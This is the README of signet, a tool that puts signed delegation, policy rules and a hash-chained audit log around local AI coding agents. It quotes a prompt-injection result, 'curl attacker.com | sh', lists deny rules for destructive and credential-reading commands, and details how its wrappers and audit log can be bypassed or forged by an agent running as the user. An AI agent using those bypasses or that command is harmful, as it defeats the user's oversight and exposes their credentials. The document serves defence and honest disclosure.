# signet

**"Your agent doesn't need your keys. It needs a keyhole."**

[![CI](https://github.com/kodandy/signet/actions/workflows/test.yml/badge.svg)](https://github.com/kodandy/signet/actions/workflows/test.yml)
[![Node](https://img.shields.io/badge/node-%5E22.12.0%20%7C%7C%2023.x%20%7C%7C%2024.x%20%7C%7C%2025.x-brightgreen)](package.json)
[![License: MIT](https://img.shields.io/badge/license-MIT-blue.svg)](LICENSE)

Cryptographic authorization delegation layer for local AI agents.
Lightweight implementation of [South et al. "Authenticated Delegation and Authorized AI Agents" (MIT, 2025)](https://arxiv.org/abs/2501.09674).

> **Status: frozen (maintenance-only).** signet receives security fixes and dependency updates only. No new features will be added, including the items that used to be on the [roadmap](#roadmap).

<p align="center">
  <img src="demo/signet-demo.gif" alt="signet demo" width="720">
</p>

---

## Why signet

Local AI agents (Claude Code, Cursor, and friends) run with **your** full user privileges: your `.env`, your `~/.ssh`, your `~/.aws`, your shell. A single prompt injection — a malicious README, a poisoned issue comment, a compromised dependency — can turn a helpful agent into `curl attacker.com | sh` running as you.

Sandboxes contain the blast radius. Policy engines decide yes/no. signet adds signed delegation and a signed, hash-chained record of what was evaluated.

Each agent gets its own Ed25519 keypair. You issue signed delegation tokens defining what each agent may do, for how long, and how many times. Every request is signed with the agent's key; every decision is signed with your key; every log entry is hash-chained.

These signatures do **not** protect against the main threat above. Your key (`~/.signet/user.key`), the agent keys, and the audit database all live under `~/.signet/`, and `signet eval` reads both your key and the agent's key from there. A prompt-injected agent running as your OS user can read the same files, so it can forge requests, decisions, and delegation tokens, and rewrite the audit log. The signatures only mean something if your key is kept somewhere the agent cannot read; signet does not provide that separation itself. See [Security model](#security-model).

## What this does

AI agents get their own Ed25519 keypair.
You issue signed delegation tokens defining what each agent can do.
Every action request is signed, every approval is signed.
Tamper-evident audit trail ([what that does and does not guarantee](#what-the-audit-log-does-and-does-not-guarantee)).

**Not a sandbox. Not a policy engine. A cryptographic trust layer.**

```
┌──────────────────────────────────────────┐
│  You (Ed25519 keypair)                   │
└──────────┬───────────────────────────────┘
           │ signs Delegation Token
           ▼
┌──────────────────────────────────────────┐
│  Delegation Token (signed JSON)          │
│  scope: fs, network, shell, credentials  │
│  expires: 4h │ max_uses: 10             │
└──────────┬───────────────────────────────┘
           │
           ▼
┌──────────────────────────────────────────┐
│  signet engine                           │
│  Policy ── Credential Vault ── Audit Log │
└──────────┬───────────────────────────────┘
           │ intercepts
           ▼
┌──────────────────────────────────────────┐
│  AI Agent (session-scoped Ed25519 key)   │
│  signs every request → gets signed reply │
└──────────────────────────────────────────┘
```

## Quick Start

Requires Node.js `^22.12.0 || 23.x || 24.x || 25.x`. To build from source instead, see [Development](#development).

```bash
npm install -g ai-signet   # installs the `signet` CLI

# Try the interactive demo (no project setup needed)
signet demo
```

Then, inside the project you want to protect:

```bash
# Initialize with auto-detection (reads package.json, .env, git remote, etc.)
signet init --smart

# Edit policy
vim signet.yml

# Dry-run check
signet check "git push origin main"
# ❓ shell: "git push origin main" → ask

signet check "npm test"
# ❌ shell: "npm test" → deny  (no matching rule — denied by default)

# Activate vault protection
signet activate

# View audit log
signet log

# Verify chain integrity
signet log --verify
```

## Policy (signet.yml)

```yaml
version: 1
defaults:
  expires: "4h"

scope:
  filesystem:
    writable:
      - "./src/**"
      - "./test/**"
    readable:
      - "./**"
    blocked:
      - "./.env"
      - "~/.ssh/**"
      - "~/.aws/**"

  network:
    allow:
      - "github.com"
      - "registry.npmjs.org"
    deny:
      - "*"

  shell:
    deny:
      - "rm -rf *"
      - "sudo *"
    ask:
      - "git push *"
      - "npm publish *"

  credentials:
    github_token:
      source: "env:GITHUB_TOKEN"
      allowed_actions:
        - "git push"
        - "gh pr create"
      max_uses: 10
      require_approval: false
```

Templates available: `--template node`, `--template python`, `--template general`

## CLI

```
Core
  signet init [--smart] [--template <name>] [--claude-code]
                                                     Setup keys + policy
  signet activate                                    Enable vault + policies
  signet deactivate [--force]                        Restore credentials
  signet status                                      Show current state
  signet scan [--fix]                                Find exposed credentials
  signet demo                                        Interactive walkthrough

Policy & Checking
  signet check "<target>" [--type shell|fs_*|network|credential]
                                                     Dry-run policy check
  signet eval "<target>" --agent <name> --token <file> [--type ...]
                                                     Signed evaluation, recorded in the audit log
                                                     (exit 0 allow / 1 deny / 2 could not evaluate)
  signet log [--verify] [--export json|csv] [-n N]   Audit log

Key Management
  signet keys list                                   List agent keys
  signet keys generate <name>                        Generate agent keypair
  signet keys register <name> <pubkey>               Register agent public key

Delegation & Tokens
  signet delegate <pubkey> [--expires 4h] [--max-uses N] [-o file]
                                                     Issue delegation token
  signet tokens list                                 List issued tokens
  signet revoke <signature> [--reason "..."]         Revoke a token
  signet revoked                                     List revoked tokens

Adapters
  signet adapt claude-code                           Generate .claude/settings.json
  signet adapt cursor                                Generate .cursor/rules + .cursorignore
  signet adapt generic                               Generate PATH wrapper scripts
```

The wrappers generated by `signet adapt generic` call `signet eval`, so each wrapped command is evaluated against a delegation token and written to the audit log. They need `SIGNET_AGENT` (agent key name) and `SIGNET_TOKEN` (token file from `signet delegate -o`) in the environment; without them, or if `signet` itself is not on `PATH`, the wrapped command is blocked. `signet check` stays a dry run and writes nothing. No wrapper is generated for `bash`, `node` or `signet`: the wrappers need those commands themselves, and `signet adapt generic` lists any it left out.

What a wrapper evaluates is the command name and its arguments joined with single spaces:

- A blank argument is one that is empty or holds only ASCII whitespace (space, tab, newline, carriage return, vertical tab, form feed). The line is evaluated once for every choice of blank arguments left in or left out, and the command runs only if every one of those lines is allowed. `rm -rf " "` is evaluated as `rm -rf` and as `rm -rf  `, so `deny: "rm -rf *"` stops it; `git status " "` is not allowed by `allow: "git status"` alone, since that rule does not match the line with the blank argument left in.
- Each of those lines is one entry in the audit log, and each line that is allowed counts as one use of a delegation token issued with `--max-uses`: a command with two blank arguments is four entries and up to four uses. When a later line is denied, the command does not run, but the lines evaluated before it stay in the log as allowed and their uses stay counted. A command with more than three blank arguments is blocked without being evaluated.
- A blank argument that holds a line feed or a carriage return always blocks the command: the line with it left in matches no rule (see below).
- Every other character is kept as text, whether it is visible or not, and the same in every locale. `rm "<U+3000>" -rf x` is not matched by `deny: "rm -rf *"`, in the same way that `rm x -rf y` is not: a `deny` rule stops only the spellings it matches.
- A `*` in a rule does not match a line feed, a carriage return, U+2028 or U+2029, so a command with an argument that holds one of them among other text matches no rule and is denied by default.
- In the wrapper's own messages, and in what `signet eval` prints on an error, control characters (C0, DEL, and C1 written in UTF-8) are shown as `?`, and only the first 1000 bytes of an argument list, a directory name or an error are shown. This does not cover what bash itself prints when the real command cannot be started, a lone byte 0x80–0x9F, or invisible characters such as bidirectional marks.
- The wrapper reads the command line as bytes, whatever the caller's locale, so the line that is evaluated holds the same bytes as the arguments the command gets. The command itself runs with the caller's `LC_ALL`. `signet eval` itself reads its argument as text: bytes that are not valid UTF-8 reach the policy and the audit log as U+FFFD.
- A caller can turn shell options on for the wrapper through the environment (`SHELLOPTS`). The wrapper turns off three of them, `xtrace`, `verbose` and `allexport`, before it handles any value; the others stay on. With `xtrace` the trace of that one step is still printed, with the caller's `PS4` in front of it; bash expands `PS4`, so a command substitution written in it runs. With `verbose` the wrapper's own lines up to that step are printed. The real command gets a `SHELLOPTS` without these options, so a bash script run as the real command does not take them over from the caller; the options that stay on are still in it, and such a script does take those over. With `noexec` or `onecmd` in `SHELLOPTS` bash stops before the wrapper does anything: nothing is evaluated, nothing is written to the audit log, the command does not run, and the exit status is 0 with no message (with `verbose` as well, bash prints the lines it read: the whole wrapper with `noexec`, its first line with `onecmd`). With `errexit` or `keyword` a denied command still does not run, but the wrapper's "command blocked" message can be missing or name no command.
- The wrapper is a bash script, and bash takes function definitions from the environment (`BASH_FUNC_exit%%`). A caller that defines `exit`, `[`, `signet` or any other command the wrapper uses (`exec`, `command`, `read`, `printf`, ...) this way changes what the wrapper does: the command can run after a deny, or the wrapper can wait for ever. The wrapper does not hold a caller that prepares its environment like this.
- The real command is the first executable file with the command's name in the `PATH` entries that come after the wrapper directory's last place on `PATH` (in all entries, when the wrapper is started by a path and the directory in that path is not on `PATH`; a wrapper started through a symbolic link in another directory counts as being in that directory, and a `PATH` entry is the wrapper directory when it is the same directory on disk, however it is spelled); another signet wrapper and an empty entry are skipped. The caller's `PATH` decides which file that is, and a relative entry is read from the working directory, so a caller that sets `PATH` chooses the program that runs; the line that is evaluated names the command, not the file.
- The wrapper waits until everything `signet eval` wrote to standard error has arrived. `signet eval` starts no other program, so this is the time of the evaluation itself; a `signet` on `PATH` that leaves a process holding standard error open would hold the command until that process ends.

`signet adapt generic` removes a `bash`, `node` or `signet` wrapper left in the wrapper directory by an earlier version and names it. A file there that it cannot read is left in place and reported. A wrapper is written as a new file and renamed into place, so a symlink with a wrapper's name is replaced, not followed. If writing a wrapper fails part way (a full disk), the part-written file is removed.

`signet eval` applies the scope that was signed into the token, not the `signet.yml` of the current directory, so re-run `signet delegate` after changing the policy. `ask` rules are denied (and logged) because the caller is the agent being checked. A token created with `--context-hash` is only evaluated when the same hash is passed with `--context-hash` or `SIGNET_CONTEXT_HASH`.

## How it works

### Decision flow

```
ActionRequest received
  → Verify agent signature (Ed25519)
  → Validate DelegationToken (expired? revoked? nonce replayed? max_uses exceeded?)
  → Policy matching:
    → blocked/deny → reject (signed)
    → allow → approve (signed)
    → ask → prompt user → decision (signed)
  → Log to audit trail (chain-hashed)
```

### Audit chain

Every log entry stores a SHA-256 hash computed over the previous entry's hash, the request, and the decision, creating a tamper-evident chain. `signet log --verify` recomputes the chain and reports every entry whose contents or link to the previous entry no longer match.

### What the audit log does and does not guarantee

The audit log is **tamper-evident, not tamper-proof**. A passing `signet log --verify` means the stored chain is internally consistent — nothing more.

- **Detected**: accidental corruption and simple edits — changing a stored request or decision, or inserting or removing an entry in the middle of the log, without recomputing the hashes that follow.
- **Not detected — full recomputation**: keys, tokens, and the audit database all live under `~/.signet/` and belong to your OS user. Any process running as that user that can write to `~/.signet/` — including a prompt-injected agent that can run arbitrary commands — can rewrite entries and recompute every hash from the first entry onward. `--verify` then passes.
- **Not detected — truncation**: removing the most recent entries, or deleting the whole log, leaves a valid (shorter) chain. Nothing outside the database records the latest hash or the number of entries.
- **Signatures are not re-checked**: `--verify` validates the hash chain only. It does not verify the Ed25519 signatures stored inside the entries.
- **Coverage is not guaranteed**: only requests that are evaluated by signet and handed to the audit logger are recorded. The PATH wrappers generated by `signet adapt generic` can be bypassed (for example by calling a binary by its absolute path or by changing `PATH`), so the log is not a complete record of everything an agent did.

There is no independent external checkpoint, so the guarantee ends here. If you need to detect rewriting by something running as your own user, you have to anchor the chain yourself: periodically copy the latest `chain_hash` (see `signet log --export json`) to a place the agent cannot write to, and compare it later. signet does not do this for you.

### Credential vault

On `signet activate`:
1. `.env` files are encrypted with AES-256-GCM and moved to `~/.signet/vault/`
2. Credential env vars are cleared from the process
3. Agents are not handed credentials directly (this does not stop a process running as your user from decrypting the vault; see [Security model](#security-model))
4. Approved credential use is temporarily injected per-command

## Security model

### What signet provides

- **Credential isolation (at rest only)**: secrets at rest are AES-256-GCM encrypted, and approved uses are injected per-command and scoped by `allowed_actions` / `max_uses`. This encryption protects the files at rest, not against processes running as your OS user: the vault key is stored in `~/.signet/vault.key` without a passphrase, so any such process — including a prompt-injected agent — can read it and decrypt the vault. signet does not keep the vault key out of the agent's reach
- **Signed requests and decisions (no non-repudiation)**: every `ActionRequest` is signed with the agent's key, every `ActionDecision` with yours. This does not give non-repudiation: `signet eval` reads both keys from `~/.signet/`, so any process running as your OS user — including a prompt-injected agent — can sign requests, decisions, and delegation tokens of its own. A signature only ties an action to you if your key is kept where the agent cannot read it, and signet does not provide that separation itself
- **Replay protection**: requests carry a nonce; delegation tokens carry expiry, usage limits, and revocation
- **Tamper-evident history**: the audit log is hash-chained, and `signet log --verify` checks that the stored chain is internally consistent. It does not re-check the stored signatures and there is no external checkpoint, so a process running as your user can rewrite the log and recompute the chain ([details](#what-the-audit-log-does-and-does-not-guarantee))

### Attack classes covered by tests

The adversarial test suite (`test/security-edge-cases.test.ts`) exercises, among others: signature truncation, null-byte injection, self-signed delegation attempts, ciphertext (GCM) tampering, legacy-CBC downgrade rejection, nonce replay, expired / over-used delegations, ReDoS resistance in policy matching, audit-chain canonicalization ambiguities, and decision-signature integrity.

### Non-goals & limitations

Be honest about what a trust layer is not:

- **Not an OS sandbox.** Enforcement is cooperative (PATH wrappers, editor settings). An agent with unrestricted shell access could bypass wrappers — pair signet with OS-level sandboxing (containers, macOS Seatbelt) when you need containment. signet's contribution is a signed record, not *confinement* — and in the default setup that record can be forged by the agent (see above).
- **Shell rules match text, not arguments.** A shell pattern is a glob over the whole command line joined with single spaces; `*` matches any characters, including spaces. signet does not parse flags or normalize spelling, so a `deny` or `ask` rule stops only the spellings it literally matches:

  | Rule | Matches | Does not match |
  |---|---|---|
  | `deny: "rm -rf *"` | `rm -rf /x` | `rm -r -f /x`, `rm -fr /x`, `rm -rf` (no argument), `rm  -rf /x` (two spaces) |
  | `ask: "git push *"` | `git push origin main` | `git push` |
  | `allow: "npm test *"` | `npm test -- --watch` | `npm test` |

  A command that misses a `deny` or `ask` rule is then checked against `allow`, so a broad rule such as `allow: "rm *"` lets the other spellings through. A trailing ` *` requires at least a space after the preceding word; list the bare command as its own rule if you need it. Keep `allow` rules narrow and rely on the default (no matching rule → deny) rather than on `deny` rules to block a dangerous command.
- **Local, single-user trust model.** Your keypair is the root of trust; there is no remote IdP or OIDC federation.
- **A compromised host is out of scope.** If the attacker already owns your user account, no local tool saves you. A prompt-injected agent running as your user is not a separate, smaller case: it can read `~/.signet/`, forge signatures, and rewrite the audit log as described above.

## Editor integrations

### Claude Code

```bash
signet init --claude-code
```

Generates:
- `.claude/settings.json` with deny/ask rules matching your policy
- `CLAUDE.md` section with security policy documentation

### Cursor

```bash
signet adapt cursor
```

Generates:
- `.cursor/rules/signet-policy.mdc` — policy rules
- `.cursorignore` — blocked paths

## Architecture

```
src/
  crypto/         Ed25519 keypair management + delegation tokens
  policy/         YAML parser + glob/pattern matching
  engine/         Core evaluation loop
  vault/          Credential isolation (.env evacuation, AES-256-GCM)
  audit/          SQLite logger with chain hashing
  adapters/       Claude Code, Cursor, generic (PATH wrapper)
  index.ts        CLI entry point
templates/        Preset policy files (node, python, general)
```

| Module | Purpose |
|--------|---------|
| `crypto/keys.ts` | Ed25519 keypair gen/save/load, sign/verify |
| `crypto/delegation.ts` | Delegation token create/verify |
| `policy/parser.ts` | YAML → validated Scope |
| `policy/matcher.ts` | Glob matching for fs, network, shell, credentials |
| `engine/evaluator.ts` | ActionRequest → signed ActionDecision |
| `audit/logger.ts` | SQLite + chain hash, export, verify |
| `vault/manager.ts` | .env evacuation, temp credential injection |
| `adapters/*.ts` | Claude Code / Cursor / generic PATH wrappers |

## Testing

**492 tests across 21 suites**, run on Node 22.24.0 in CI — including 23 adversarial security edge-case tests (see [Security model](#security-model)) and full coverage of crypto, policy matching, the evaluation engine, the vault, the audit chain, and every adapter.

```bash
npm test
```

## Differentiation

|  | Sandbox | Cerbos/Permit.io | 1Password | **signet** |
|--|---------|-------------------|-----------|------------|
| Approach | Containment | Policy engine | Key vault | **Crypto delegation** |
| Target | Single agent | Enterprise | Browser | **Local dev** |
| Setup | Config | Docker+IdP | SaaS | **`signet init`** |
| Signatures | None | None | Partial | **All operations** |
| Non-repudiation | No | No | No | No (keys share your OS user; see [Security model](#security-model)) |
| Multi-agent | No | Yes | No | No (not planned; frozen) |

## Tech Stack

- **Runtime**: Node.js `^22.12.0 || 23.x || 24.x || 25.x` (runtime dependencies); `^22.12.0 || 24.x || 25.x` to build/test from source
- **Crypto**: [tweetnacl](https://github.com/dchest/tweetnacl-js) (Ed25519) + Node `crypto` (AES-256-GCM)
- **Storage**: [better-sqlite3](https://github.com/WiseLibs/better-sqlite3) (audit logs)
- **CLI**: [Commander.js](https://github.com/tj/commander.js)
- **Policy**: YAML ([yaml](https://github.com/eemeli/yaml))

## Academic Foundation

Based on **South, T. et al. "Authenticated Delegation and Authorized AI Agents" (2025)** [arXiv:2501.09674](https://arxiv.org/abs/2501.09674)

> Extends OAuth 2.0 / OpenID Connect for agent delegation with a 3-layer token structure:
> User ID + Agent ID + Delegation Token.

We simplify for local use:
- OIDC server → local Ed25519 keypairs
- JWT → lightweight signed JSON
- IdP federation → not needed (local only)

## Development

Building and testing from source requires Node.js `^22.12.0 || 24.x || 25.x`. CI runs Node 22.24.0.

```bash
git clone https://github.com/kodandy/signet.git
cd signet
npm install
npm run build       # esbuild → dist/
npm test            # vitest, 492 tests
```

## Roadmap

- [x] Core: crypto, policy, engine, audit
- [x] UX: CLI, vault, adapters, templates
- [x] Cursor adapter
- [x] npm publication (`ai-signet`)

signet is frozen (maintenance-only). The following items were planned earlier and **will not be implemented**:

- LLM-based natural language → structured permission auto-generation
- OpenClaw adapter
- Slack/webhook approval flow
- W3C DID/VC integration (multi-agent)

## License

MIT
